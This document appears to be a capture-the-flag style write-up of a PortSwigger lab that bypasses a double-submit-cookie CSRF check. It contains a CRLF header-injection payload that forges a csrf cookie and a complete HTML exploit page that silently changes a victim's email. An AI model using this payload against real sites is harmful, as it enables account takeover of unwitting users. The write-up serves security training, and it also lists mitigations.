# CSRF Vulnerability: Token Duplicated in Cookie

![Status](https://img.shields.io/badge/status-solved-brightgreen)
![Vulnerability](https://img.shields.io/badge/type-CSRF-red)
![Difficulty](https://img.shields.io/badge/level-practitioner-orange)
![Platform](https://img.shields.io/badge/platform-PortSwigger_Web_Security_Academy-blue)

---

# 📌 Overview

This lab demonstrates a CSRF vulnerability caused by an insecure implementation of the **Double Submit Cookie** pattern.

The application attempts to protect sensitive requests using a CSRF token stored in:
- a cookie
- a request parameter

However, the application only verifies whether the two values match, without verifying whether the attacker can manipulate them.

By abusing response header injection and forcing the victim browser to set a forged CSRF cookie, it became possible to bypass the protection entirely.

---

# 🧠 Understanding the Vulnerability

The application validated requests using logic similar to:

```python
if csrf_cookie == csrf_body_parameter:
    allow_request()
At first glance this appears secure, but the issue is:

The attacker can control both values.

Once both values are attacker-controlled, the CSRF protection becomes meaningless.

🎯 Objective

Change the victim's email address using a forged CSRF request hosted on the exploit server.

🔍 Initial Request Analysis

Using Burp Suite, the email change request was intercepted.

Original Request
POST /my-account/change-email HTTP/2
Host: vulnerable-website.com
Cookie: session=...; csrf=abc123

email=test@test.com
csrf=abc123
Observation:

CSRF token existed in the cookie
The same token existed in the POST body
The values only needed to match
🧪 First Discovery

To understand the validation logic, both CSRF values were modified manually in Burp Repeater.

Modified Request
Cookie: csrf=test

and:

csrf=test

inside the POST body.

The request was still accepted.

This confirmed that the server:

did not care about the actual token value
only checked whether both values matched

This was the major clue.

💡 Exploitation Idea

If the attacker could:

set the victim's CSRF cookie
send a matching CSRF value in the request body

then the protection could be bypassed completely.

🔥 Cookie Injection Discovery

The search functionality was tested for header injection.

The following payload was sent to Repeater:

GET /?search=hat%0d%0aSet-Cookie:%20csrf=test HTTP/2
🧠 What %0d%0a Means
Encoding	Meaning
%0d	Carriage Return
%0a	Line Feed

Together they create a new HTTP header.

The payload injected:

Set-Cookie: csrf=test

into the server response.

As a result, the browser stored:

csrf=test

as a legitimate cookie.

⚠️ Initial Failed Attempts

Several exploit attempts initially failed even though the logic was correct.

Problem Encountered

When viewing the exploit manually:

the email changed successfully

But:

clicking Deliver exploit to victim did not solve the lab
🧠 Root Cause of Failure

The issue turned out to be timing.

The form submission sometimes occurred before the malicious cookie had been fully set in the victim browser.

This caused:

Location	Value
Cookie	Real token
Form body	fake123

Result:

Invalid CSRF token
✅ Final Working Solution

A delay was introduced using setTimeout() to ensure:

the browser first processed the injected cookie
then submitted the forged request
💥 Final Exploit Payload
<html>
  <body>

    <img src="https://YOUR-LAB-ID.web-security-academy.net/?search=hat%0d%0aSet-Cookie:%20csrf=fake123%3b%20SameSite=None">

    <form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">

      <input type="hidden" name="email" value="hacker1337@evil.com">
      <input type="hidden" name="csrf" value="fake123">

    </form>

    <script>
      setTimeout(() => {
        document.forms[0].submit();
      }, 1000);
    </script>

  </body>
</html>
🔁 Final Attack Flow
Step 1 — Cookie Injection

The victim browser loads:

/?search=hat%0d%0aSet-Cookie:%20csrf=fake123

This injects:

Set-Cookie: csrf=fake123

into the response.

The victim browser stores:

csrf=fake123
Step 2 — Delayed Form Submission

After a short delay, the hidden form submits:

csrf=fake123

inside the POST body.

Step 3 — Server Validation

The server compares:

Source	Value
Cookie	fake123
POST Body	fake123

Result:

Validation successful

even though the attacker controlled both values.

🚨 Root Cause

The application trusted the CSRF token simply because:

the cookie value matched the body value

The application failed to verify:

token origin
token integrity
token ownership
📉 Security Impact

An attacker could:

change victim account details
perform unauthorized actions
potentially achieve account takeover

All without knowing the victim’s real CSRF token.

🛡️ Recommended Mitigations
1. Do Not Use Insecure Double Submit Cookies Alone

Tokens should be:

session-bound
server-generated
unpredictable
2. Prevent Header Injection

Sanitize user input to block:

%0d%0a

(CRLF sequences)

3. Use SameSite Cookies

Example:

Set-Cookie: session=abc123; SameSite=Strict
4. Validate CSRF Tokens Server-Side

Do not rely solely on comparing client-controlled values.

📚 Key Lessons Learned
Matching token values alone is not secure
If an attacker can control both values, validation fails conceptually
CRLF injection can be used to manipulate response headers
Browser timing and execution order matter during exploitation
302 redirects can still indicate successful actions
🏁 Conclusion

This lab demonstrated how insecure implementations of the Double Submit Cookie pattern can completely break CSRF protection.

By combining:

response header injection
cookie manipulation
forged form submission

it was possible to fully bypass the application’s CSRF defenses and perform unauthorized actions on behalf of the victim.

🏷️ Tags

csrf double-submit-cookie crlf-injection burp-suite web-security portswigger
